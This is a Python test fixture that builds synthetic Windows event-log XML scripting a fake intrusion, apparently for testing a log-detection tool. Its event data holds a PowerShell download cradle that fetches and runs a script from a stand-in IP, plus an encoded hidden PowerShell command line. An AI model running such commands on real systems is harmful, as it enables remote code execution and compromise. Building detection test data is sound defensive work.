"""Generate Windows event XML in the exact shape `wevtutil qe ... /f:xml` prints. Synthetic data only."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
from xml.sax.saxutils import escape, quoteattr

BASE = datetime(2026, 12, 18, 19, 0, 0, tzinfo=timezone.utc)
CHANNEL = {4624: "Security", 4625: "Security", 4688: "Security", 4698: "Security", 4720: "Security",
           4728: "Security", 4732: "Security", 4756: "Security", 1102: "Security", 7045: "System", 104: "System",
           4104: "Microsoft-Windows-PowerShell/Operational", 1: "Microsoft-Windows-Sysmon/Operational",
           10: "Microsoft-Windows-Sysmon/Operational", 5001: "Microsoft-Windows-Windows Defender/Operational",
           5007: "Microsoft-Windows-Windows Defender/Operational"}
PROVIDER = {"Security": "Microsoft-Windows-Security-Auditing", "System": "Service Control Manager",
            "Microsoft-Windows-PowerShell/Operational": "Microsoft-Windows-PowerShell",
            "Microsoft-Windows-Sysmon/Operational": "Microsoft-Windows-Sysmon",
            "Microsoft-Windows-Windows Defender/Operational": "Microsoft-Windows-Windows Defender"}

_counter = [1000]


def ev(eid: int, seconds: float, data: dict | None = None, computer: str = "WS-CAGRI",
       channel: str | None = None, provider: str | None = None) -> str:
    _counter[0] += 1
    ch = channel or CHANNEL.get(eid, "Security")
    prov = provider or PROVIDER.get(ch, "Test")
    t = (BASE + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z"
    fields = "".join(f"<Data Name={quoteattr(k)}>{escape(str(v))}</Data>" for k, v in (data or {}).items())
    return (f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
            f"<Provider Name={quoteattr(prov)}/><EventID>{eid}</EventID><Level>0</Level>"
            f"<TimeCreated SystemTime='{t}'/><EventRecordID>{_counter[0]}</EventRecordID>"
            f"<Channel>{escape(ch)}</Channel><Computer>{escape(computer)}</Computer></System>"
            f"<EventData>{fields}</EventData></Event>")


def fail(seconds, user="administrator", ip="203.0.113.50"):
    return ev(4625, seconds, {"TargetUserName": user, "IpAddress": ip, "LogonType": "3",
                              "Status": "0xc000006d", "SubStatus": "0xc000006a"})


def logon(seconds, user="administrator", ip="203.0.113.50", logon_type="3"):
    return ev(4624, seconds, {"TargetUserName": user, "IpAddress": ip, "LogonType": logon_type,
                              "LogonProcessName": "NtLmSsp"})


def scenario() -> str:
    """A believable, fully synthetic intrusion story used by the README demo and tests."""
    parts = []
    # Normal noise: one typo by a real user, normal logons
    parts += [fail(0, "cagri", "192.168.1.20"), logon(5, "cagri", "192.168.1.20", "2")]
    # 1) Password spraying from the internet
    for i, u in enumerate(["admin", "test", "user", "backup", "sql", "guest"]):
        parts.append(fail(600 + i * 20, u))
    # 2) Brute force against Administrator, then success
    parts += [fail(900 + i * 15) for i in range(14)]
    parts.append(logon(1120, logon_type="10"))
    # 3) New account added to Administrators
    parts.append(ev(4720, 1300, {"TargetUserName": "support$", "SubjectUserName": "Administrator"}))
    parts.append(ev(4732, 1310, {"TargetUserName": "Administrators", "MemberName": "CN=support$",
                                 "SubjectUserName": "Administrator"}))
    # 4) Defender weakened, encoded download cradle
    parts.append(ev(5001, 1400, {"Product Name": "Microsoft Defender Antivirus"}))
    parts.append(ev(4104, 1450, {"ScriptBlockText": "$c=New-Object Net.WebClient;IEX $c.DownloadString("
                                                    "'http://198.51.100.7/a.ps1')", "ScriptBlockId": "x"}))
    parts.append(ev(4688, 1451, {"NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                                 "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                                 "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"}))
    # 5) Persistence and credential theft
    parts.append(ev(7045, 1500, {"ServiceName": "WinUpdateSvc",
                                 "ImagePath": r"C:\Users\Public\svc.exe", "ServiceType": "user mode service"}))
    parts.append(ev(10, 1550, {"SourceImage": r"C:\Users\Public\svc.exe",
                               "TargetImage": r"C:\Windows\system32\lsass.exe", "GrantedAccess": "0x1010"}))
    # 6) Covering tracks
    parts.append(ev(1102, 1600, {"SubjectUserName": "support$"}))
    return "\r\n".join(parts) + "\r\n"
